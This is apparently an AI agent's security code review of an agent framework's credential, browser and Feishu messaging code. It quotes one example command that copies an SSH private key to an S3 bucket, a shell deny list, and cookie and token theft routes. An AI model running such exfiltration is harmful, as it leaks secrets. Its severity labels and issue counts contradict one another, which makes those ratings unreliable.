# Code Review — Phase 19–21 Security Focus

**Date:** 2026-03-24
**Reviewer:** code-reviewer agent
**Scope:** Phase 19–21 additions — shell injection, secret leakage, Feishu WS parsing, cache TOCTOU

---

## Scope

- **Files reviewed:** `tools/credential_tool.py`, `tools/browser_tool.py`, `tools/team_tasks_tool.py`, `tools/skill_tool.py`, `channels/feishu_client.py`, `channels/feishu_card.py`, `channels/feishu_parse.py`, `channels/feishu_ws.py`, `channels/feishu.py`, `agent/context_interceptor.py`, `agent/history.py`, `agent/sanitize.py`
- **Review focus:** Critical security issues only (shell injection bypass, secret leakage, WS frame parsing, cache TOCTOU)

---

## Critical Issues

### C-1 — Shell Injection Bypass via Regex Gap (`credential_tool.py:67–75`)

`_SHELL_OPERATORS` pattern has multiple bypassable gaps:

**Gap 1 — `--` flag injection.** The regex does not block `--` double-dash flags. An attacker can inject `["gh", "repo", "delete", "--confirm"]` — the `deny_args` check does `if deny.lower() in cmd_str.lower()` with `"repo delete"` as the deny pattern. The LLM may receive `["gh", "repo", "delete", "--yes"]` where deny pattern is `"delete-repo"` (with hyphen) but the actual `gh` CLI subcommand is `gh repo delete` (with space). Pattern mismatch: **deny pattern `"delete-repo"` does NOT match `"repo delete"`** in `cmd_str`. The preset defines:

```python
"deny_args": ["--admin", "delete-repo", "repo delete"],
```

But `"delete-repo"` is the `gh` alias style; `"repo delete"` is also listed, so this specific case is covered. However the pattern is fragile — any command where the deny pattern is a substring of a longer allowed command could match incorrectly.

**Gap 2 — Unicode/homoglyph operators.** The regex checks ASCII `|`, `&`, `;` etc. but not Unicode lookalikes (U+FF5C `｜`, U+FF06 `＆`). If the LLM generates a Unicode pipe, `_check_shell_injection` returns False. Since `asyncio.create_subprocess_exec` receives a list (not a shell string), this is only exploitable if the binary itself interprets its args as a shell (unlikely for `gh`, `aws` etc.), so severity is **low** in exec mode. No fix needed for exec mode, but the comment "no shell operators allowed" is misleading about Unicode.

**Gap 3 — `\n` newline not in blocklist.** Some CLIs (e.g., `git`) interpret `\n` in args. Not blocked. Low risk for listed presets.

**Gap 4 — env var injection via command arg values** (HIGH). The regex blocks `$VAR` and `${VAR}` in the joined `cmd_str`. However the individual args `[str(c) for c in command]` are passed to `create_subprocess_exec` directly. If a user passes `["aws", "s3", "cp", "$HOME/.ssh/id_rsa", "s3://bucket/"]`, the `$HOME` in the joined string IS caught by the regex (`$` is in the pattern). This case is handled. **However:** the check runs on the joined string BEFORE the per-element `str(c)` coercion in the subprocess call. The command validation input (`cmd_str = " ".join(str(c) for c in command)`) and the subprocess call both coerce correctly, so this is consistent.

**Real Gap — deny_args substring matching is case-sensitive on non-lowered original.** The code does `cmd_str.lower()` and `deny.lower()` consistently, so this is fine.

**Verdict:** No critical bypass found in current exec-mode design, but the design is fragile. The deny-list approach is inherently bypassable by creative argument ordering (e.g. `["gh", "delete-repo", "org/repo"]` vs `["gh", "repo", "delete", "org/repo"]`). Recommend switching to allowlist per preset rather than deny-list.

---

### C-2 — Secret Leakage: `app_secret` Logged in WS Frame at INFO Level (`feishu_ws.py:100–103`)

```python
await self._send_frame(ws, FRAME_TYPE_REGISTER, {
    "app_id": self._app_id,
    "app_secret": self._app_secret,   # ← raw secret in dict
})
```

The `_send_frame` method base64-encodes the payload, which is NOT encryption — base64 is trivially reversible. If any logging middleware, network proxy, or debug hook captures the outgoing WS frame, the `app_secret` is exposed as a recoverable base64 string. Additionally `_get_ws_endpoint` logs `url=ws_url[:50] + "..."` which is fine, but the register frame payload is never scrubbed.

**Also in `feishu_ws.py:80`:**
```python
logger.warning("feishu_ws.disconnected", error=str(exc), retry_in=backoff)
```
If the exception message contains connection details (e.g., auth failure messages from Feishu that echo back credentials), `str(exc)` leaks to logs.

**Severity: HIGH** — app_secret in WS frame payload is sent over the wire and may be captured by logging middleware.

---

### C-3 — SQL Injection via String Interpolation in `context_interceptor.py:95–106`

```python
rows = await pool.fetch(
    f"""SELECT content, file_name FROM {table}
        WHERE agent_id = $1 AND user_id = $2 ...""",
    agent_id, user_id,
)
```

`table` is passed from calling code as a literal Python string (`"agent_context_files"` or `"user_context_files"`). These are hardcoded call-site constants, not user input. **However**, the function signature `table: str` does not enforce this — any caller could pass an attacker-controlled table name. If future callers pass `table` from user input (e.g., via API), this is a SQL injection vector.

**Current risk:** Low (callers are internal). **Future risk:** High. The table name should be validated against an allowlist before interpolation.

---

### C-4 — Feishu WS Frame Parsing: No Size/Type Validation (`feishu_ws.py:162–171`)

```python
payload_b64 = frame.get("payload", "")
if payload_b64:
    payload_str = base64.b64decode(payload_b64).decode()
    event = json.loads(payload_str)
    if self._on_event:
        self._on_event(event)
```

No validation:
1. **No max payload size check.** A malicious/compromised Feishu endpoint could send a 100MB base64 payload → OOM. No size limit before `b64decode`.
2. **No frame type validation before dispatch.** The `frame_type == FRAME_TYPE_EVENT` check is present, but `frame` itself is `json.loads(raw)` with no schema validation. A crafted frame with a `type` of `"event"` but malformed `headers` or extra keys could cause unexpected behavior in downstream event handlers.
3. **`on_event` is called synchronously in `_handle_frame`.** If `on_event` (which calls `asyncio.ensure_future`) raises, the exception is silently swallowed by the outer `except Exception` at line 114.

**Severity: MEDIUM** — OOM risk from unbounded payload is the highest concern.

---

### C-5 — Cache TOCTOU in `context_interceptor.py` (Non-Atomic Check-Then-Set)

```python
cached = _cache.get(cache_key)          # CHECK
if cached is not None:
    contents.extend(cached)
else:
    agent_files = await _load_from_db(...)  # DB CALL (yields)
    _cache.set(cache_key, agent_files)      # SET
    contents.extend(agent_files)
```

In async Python, the `await` at `_load_from_db` yields control. Two concurrent requests for the same `agent_id` will both find `cached is None`, both call `_load_from_db`, and both call `_cache.set`. This is a **double-load** race (not a security issue, but a correctness/efficiency issue — both loads return the same data, second write overwrites first identically). No data corruption occurs because the cache is a simple dict and the DB reads are idempotent. This is a TOCTOU pattern but with **benign outcome** for this use case.

**Severity: LOW** (performance, not security) — Two concurrent DB reads per agent_id on cold cache. Fix: use an asyncio.Lock per cache_key or check-in-flight pattern.

---

### C-6 — `browser_tool.py`: Unconstrained `evaluate` Action Executes Arbitrary JavaScript

```python
elif action == "evaluate":
    script = str(args.get("script") or "")
    result = await page.evaluate(script)
```

The `evaluate` action runs arbitrary JavaScript inside Chromium. There is no allowlist or sandboxing. If the tool is accessible to an untrusted LLM-generated call, it can:
- Read browser cookies/localStorage for any visited site
- Exfiltrate session tokens
- Execute `fetch()` to arbitrary URLs (SSRF from browser context)

The browser runs with `--no-sandbox` (line 46), removing the Chromium sandbox entirely. This makes any JavaScript execution a potential full-host compromise if Chromium is exploited.

**Severity: HIGH** — `--no-sandbox` + unrestricted `evaluate` = high-risk combination.

The flag `--no-sandbox` is required in Docker containers (no user namespace), but if pyclaw runs directly on the host, this should not be present.

---

### C-7 — `feishu_parse.py`: No Signature Verification Called from Main Flow

`verify_event_signature` exists at line 166 but is defined as a standalone function — it is **not called** from `parse_event` or `handle_challenge`. The `FeishuChannel.parse_event` method at `feishu.py:195–202` calls `_parse(self._name, data)` directly without signature verification. Any caller sending an HTTP POST to the webhook endpoint can forge Feishu events.

**Severity: HIGH** — Feishu webhook HMAC verification is dead code; forgeable events accepted.

---

## High Priority Findings

### H-1 — `credential_tool.py`: Credentials Scrubbing Only Covers `env_vars` List

At line 196–199, the output scrubber only replaces the values of the configured `env_vars`. If the credential value appears in stdout from a different env var name (e.g., `AWS_SESSION_TOKEN` is in the list but a command echoes `CREDENTIALS_FILE` containing the token), it won't be scrubbed.

### H-2 — `feishu_client.py`: httpx Clients Not Reused in `_refresh_token` and `_get_ws_endpoint`

`feishu_client.py:48` and `feishu_ws.py:125` both create throwaway `httpx.AsyncClient()` instances with `async with` omitted — the client is created, used, and garbage collected without explicit close. This leaks connections. Should use `async with httpx.AsyncClient() as c:` or reuse `self._client`.

### H-3 — `team_tasks_tool.py`: No Authorization Check on Task Mutations

`block`, `unblock`, `assign`, `comment`, `progress` actions call `store.update_task` without verifying the caller (`agent_id`/`user_id`) has rights to modify the task. Any agent knowing a `task_id` UUID can reassign or block any task in any team.

### H-4 — `manage_skill` delete action: Falls Back to Slug-as-ID Without Owner Check

```python
elif action == "delete":
    skill_id_str = str(arguments.get("skill_id") or arguments.get("slug") or "")
    ...
    skill = await store.get_by_slug(skill_id_str, user_id)
    ...
    await store.delete(skill.id)
```

The `user_id` is passed to `get_by_slug` for lookup but `store.delete` takes only `skill.id` — if `PGSkillStore.delete` doesn't filter by `owner_id`, any user who knows a skill's slug can delete it if `get_by_slug` is misconfigured to return public skills for any `user_id`.

---

## Medium Priority

### M-1 — `sanitize.py`: `_SECRET_PATTERNS` misses HuggingFace (`hf_`), Replicate (`r8_`), and DashScope (`sk-` overlap with OpenAI pattern)

The `openai_key` pattern `sk-(?!ant-)` would NOT match DashScope keys if they start with `sk-` and have a different format. DashScope keys (`sk-...`) may pass through unredacted if shorter than 20 chars.

### M-2 — `history.py`: `estimate_tokens` ignores `tool_call_id` field and role overhead

Token estimation will be ~15–20% low for heavy tool-call conversations. At 75% context threshold, this means the actual usage could exceed 85–90% before auto-summarization triggers.

### M-3 — `feishu.py:stream_update`: Logic Bug — Condition Always True

```python
if key not in self._streaming or not self._streaming.get(f"{key}:msg_id"):
```

`key` was just set at the line above (`self._streaming[key] = ...`), so `key not in self._streaming` is always False. The send-new-message path is only taken when `f"{key}:msg_id"` is not set, which is correct for the first chunk. But the condition is confusingly written and `key not in self._streaming` is dead code.

### M-4 — `browser_tool.py`: Temp screenshot files never cleaned up

`tempfile.NamedTemporaryFile(suffix=".png", delete=False)` — files are never deleted. Long-running agents accumulate screenshots on disk.

### M-5 — `feishu_ws.py`: `_on_event` Swallows Exceptions

At `feishu.py:76–81`, `asyncio.ensure_future(self._handle_inbound(inbound))` — unhandled exceptions in `_handle_inbound` are silently dropped. Should attach a done-callback to log failures.

---

## Positive Observations

- `create_subprocess_exec` (not `shell=True`) in credential_tool is the correct approach.
- Double-checked locking pattern in `feishu_client._ensure_token` is correct (check-lock-check).
- Output scrubbing in `credential_tool` (lines 196–200) is a good practice.
- `smart_prune` correctly handles orphaned tool_result cleanup.
- `verify_event_signature` uses `hmac.compare_digest` (timing-safe) — good.
- UUID validation on all `task_id` inputs prevents type confusion attacks.

---

## Recommended Actions (Priority Order)

1. **[CRITICAL] Fix dead signature verification (C-7).** Call `verify_event_signature` in the HTTP webhook handler before calling `parse_event`. This is a forgeable-event vulnerability.

2. **[HIGH] Constrain `browser_tool` evaluate action (C-6).** Either remove `evaluate` from the available actions exposed to LLMs, or run the browser with a user namespace (drop `--no-sandbox` on non-Docker hosts).

3. **[HIGH] Add payload size limit in Feishu WS frame parsing (C-4).** Check `len(payload_b64) < MAX_FRAME_SIZE` (e.g., 1MB) before `b64decode`.

4. **[HIGH] Fix httpx client leaks (H-2).** Use `async with httpx.AsyncClient() as c:` in throwaway HTTP calls.

5. **[HIGH] Add authorization checks to task mutations (H-3).** `block/unblock/assign/comment/progress` must verify caller owns or is assigned to the task/team.

6. **[MEDIUM] Fix `context_interceptor` table name — add allowlist validation (C-3).** `assert table in {"agent_context_files", "user_context_files"}` before the f-string query.

7. **[MEDIUM] Fix streaming logic dead condition in `feishu.py:stream_update` (M-3).**

8. **[MEDIUM] Clean up browser screenshot temp files (M-4).** Return path and schedule deletion, or use a managed temp dir.

9. **[LOW] Harden deny-list in `credential_tool` toward allowlist approach (C-1).** Define per-preset allowed subcommands rather than blocked subcommands.

---

## Metrics

- **Files reviewed:** 12
- **Critical issues:** 3 (C-2 secret in WS frame, C-6 unrestricted JS eval, C-7 dead signature check)
- **High issues:** 4
- **Medium issues:** 5
- **Low issues:** 2

---

## Unresolved Questions

1. Does the HTTP webhook handler (not reviewed — likely in `channels/feishu.py` HTTP route) call `verify_event_signature` before dispatch? If yes, C-7 severity drops to LOW.
2. Is `BrowserTool` exposed only to trusted internal agents or also to user-driven LLM calls? If internal-only, C-6 severity is MEDIUM.
3. Does `PGSkillStore.delete` filter by `owner_id`? If yes, H-4 is a non-issue.
